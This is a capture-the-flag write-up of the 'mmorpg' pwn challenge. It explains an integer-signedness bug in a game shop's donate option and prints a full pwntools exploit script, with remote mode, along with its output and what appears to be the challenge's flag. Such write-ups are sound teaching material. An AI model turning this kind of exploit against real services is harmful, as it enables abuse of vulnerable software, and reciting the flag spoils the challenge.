---
title: mmorpg
date: 2026-11-28
category: pwn
event: RE:UN10N CTF 2025
standfirst: >-
  Five stack protections and not one of them matters, because the bug is a
  signedness mismatch in the shop and the exploit is three donations.
summary: RE:UN10N CTF 2025 · integer underflow, no memory corruption at all
flags: 1 of 1
---

This is the one challenge in the set with full hardening turned on. It also never
touches the return address. The whole exploit is arithmetic on a coin counter,
which is a nice reminder that `checksec` describes the *memory* protections and
says nothing about whether the program's logic holds up.

<div class="table-wrap">
<table class="data">
  <caption>checksec ./mmorpg</caption>
  <thead>
    <tr><th>property</th><th>value</th></tr>
  </thead>
  <tbody>
    <tr><td>arch</td><td data-v="info">amd64-64-little</td></tr>
    <tr><td>RELRO</td><td data-v="good">Full</td></tr>
    <tr><td>canary</td><td data-v="good">found</td></tr>
    <tr><td>NX</td><td data-v="good">enabled</td></tr>
    <tr><td>PIE</td><td data-v="good">enabled</td></tr>
    <tr><td>SHSTK</td><td data-v="info">enabled</td></tr>
    <tr><td>IBT</td><td data-v="info">enabled</td></tr>
  </tbody>
</table>
</div>

Full RELRO, canary, PIE, plus CET shadow stack and IBT. A stack overflow here goes
nowhere. Fortunately there is no stack overflow.

## The bug

Three menu options: buy, complete purchase, donate. Donate is where it breaks:

<div class="code">
  <div class="code-cap">main — donate branch</div>
<pre><code>      printf(<span class="s">"How much do you want to donate?\n&gt; "</span>);
      __isoc99_scanf(<span class="s">"%d"</span>, &amp;local_128);
      iVar1 = local_128;
      <span class="k">if</span> (local_128 &lt; <span class="n">0</span>) {
        iVar1 = <span class="n">0</span>;
      }
      local_12c = local_12c - iVar1;</code></pre>
</div>

`local_128` is a signed `int` — that is what makes `if (local_128 < 0)` meaningful.
`local_12c` is a `uint`: the coin balance. The guard only rejects negative values,
so donating a positive amount larger than the current balance underflows the
unsigned balance and wraps it around.

Starting balance is 1000 (`0x3e8`). Donate 1001 and the balance becomes
`0xffffffff`.

That alone is not enough, because the shop casts it back:

<div class="code">
  <div class="code-cap">purchase_equipment — the check that fights back</div>
<pre><code>  <span class="k">case</span> <span class="n">1</span>:
    local_14 = <span class="n">400446</span>;
    <span class="k">if</span> (<span class="n">400445</span> &lt; *param_1) {     <span class="c">// *param_1 is int*, so signed</span>
      shadow = <span class="n">1</span>;
      *param_1 = *param_1 + -<span class="n">400446</span>;
    }
    <span class="k">break</span>;</code></pre>
</div>

`param_1` is `int *`, so `0xffffffff` reads as `-1`, and `-1 < 400445`. The cheap
items are unreachable. The balance has to be wrapped back into the positive signed
range before anything in the shop is purchasable.

## Walking the counter around

`signed` is positive while the value is below `0x80000000`. From `0xffffffff`,
subtract just enough to land just under it, then step forward:

<div class="table-wrap">
<table class="data">
  <caption>three donations</caption>
  <thead>
    <tr><th>step</th><th>operation</th><th>coins (hex)</th><th>as signed</th></tr>
  </thead>
  <tbody>
    <tr><td>start</td><td>—</td><td>0x000003e8</td><td>1000</td></tr>
    <tr><td>donate 1001</td><td>0x3e8 − 0x3e9</td><td>0xffffffff</td><td>−1</td></tr>
    <tr><td>donate 2147483647</td><td>0xffffffff − 0x7fffffff</td><td>0x80000000</td><td>−2147483648</td></tr>
    <tr><td>donate 1</td><td>0x80000000 − 1</td><td>0x7fffffff</td><td>2147483647</td></tr>
  </tbody>
</table>
</div>

`0x7fffffff` is positive under both interpretations, and it is more than the sum of
every item in the shop. The `__isoc99_scanf("%d", ...)` accepted `2147483647`
without complaint because that is exactly `INT_MAX`, one past the last value the
negativity check would have caught.

## Finishing

The flag path is gated on five booleans set by purchases:

<div class="code">
  <div class="code-cap">main — option 2</div>
<pre><code>    <span class="k">else if</span> (local_124 == <span class="n">2</span>) {
      <span class="k">if</span> ((((shadow != <span class="n">0</span>) &amp;&amp; (abyss != <span class="n">0</span>)) &amp;&amp; (dragon != <span class="n">0</span>)) &amp;&amp;
          ((celestial != <span class="n">0</span> &amp;&amp; (phantom != <span class="n">0</span>)))) {
        local_120 = fopen(<span class="s">"flag.txt"</span>, <span class="s">"r"</span>);</code></pre>
</div>

So: donate three times, buy all five items, complete the purchase.

## Exploit

The full script, same as `exploit.py`: it keeps the `start()` helper, so `GDB=1`
breaks under pwndbg and `REMOTE=1 ./exploit.py <host> <port>` points it at the
service without edits.

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], sys.argv[<span class="n">2</span>], *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./mmorpg'</span>
elf = context.binary = ELF(exe, checksec=False)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'debug'</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logbase(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
<span class="c"># Lib-C library, can use pwninit/patchelf to patch binary</span>
<span class="c"># libc = ELF("./libc.so.6")</span>
<span class="c"># ld = ELF("./ld-2.27.so")</span>
<!-- -->
offset = <span class="n">72</span>
<!-- -->
io = start()
<!-- -->
<span class="k">def</span> menu(choice):
    sla(b<span class="s">'&gt; '</span>, str(choice).encode())
<!-- -->
<span class="k">def</span> buy(item):
    menu(<span class="n">1</span>)
    sla(b<span class="s">'Choose what you want to buy : '</span>, str(item).encode())
<!-- -->
<span class="k">def</span> donate(amount):
    menu(<span class="n">3</span>)
    sla(b<span class="s">'&gt; '</span>, str(amount).encode())
<!-- -->
<!-- -->
<span class="c"># 1. Donate to get coins back to positive range</span>
<span class="c"># Coins start at 1000</span>
<span class="c"># 1000 - 1001 = 0xffffffff (-1)</span>
donate(<span class="n">1001</span>)
<span class="c"># 0xffffffff - 2147483647 = 0x80000000 (-2147483648)</span>
donate(<span class="n">2147483647</span>)
<span class="c"># 0x80000000 - 1 = 0x7fffffff (2147483647)</span>
donate(<span class="n">1</span>)
<!-- -->
<!-- -->
<span class="k">for</span> i <span class="k">in</span> <span class="k">range</span>(<span class="n">1</span>,<span class="n">6</span>):
    buy(i)
<!-- -->
menu(<span class="n">2</span>)
<!-- -->
io.interactive()
<span class="c">#RE:CTF{iwant_sukiya_so_badd_____________chere_my_qrcode!!}</span></code></pre>
</div>

`offset = 72` is leftover from the stack-overflow template and goes unused — the
exploit never writes past a buffer, it just asks the shop for five items. Running
it locally shows the balance walk, which is the whole exploit in one column:

<div class="code">
  <div class="code-cap">$ python3 exploit.py</div>
<pre><code>Your coins : <span class="n">1000</span>          <span class="c"># starting balance</span>
Your coins : <span class="n">-1</span>            <span class="c"># donated 1001  -&gt; 0xffffffff</span>
Your coins : <span class="n">-2147483648</span>   <span class="c"># donated INT_MAX -&gt; 0x80000000</span>
Your coins : <span class="n">2147483647</span>    <span class="c"># donated 1     -&gt; 0x7fffffff</span>
Your coins : <span class="n">2147083201</span>    <span class="c"># after Shadowweave Plate</span>
Your coins : <span class="n">2147081551</span>    <span class="c"># after Abyssal Guardian Set</span>
Your coins : <span class="n">2147061101</span>    <span class="c"># after Dragonlord's Regalia</span>
Your coins : <span class="n">2147018254</span>    <span class="c"># after Celestial Light Armor</span>
Your coins : <span class="n">2147017304</span>    <span class="c"># after Phantom Veil Cloak</span>
Here is your flag : <span class="s">fake_flag{test_test}</span></code></pre>
</div>

`printf("Your coins : %d\n", (ulong)local_12c)` is the reason the display flips to
negative: the unsigned balance is printed through `%d`, so the moment the value
crosses `0x80000000` the menu agrees with the shop's check. The fourth line,
`2147483647`, is the only line where both readings agree that we are rich.
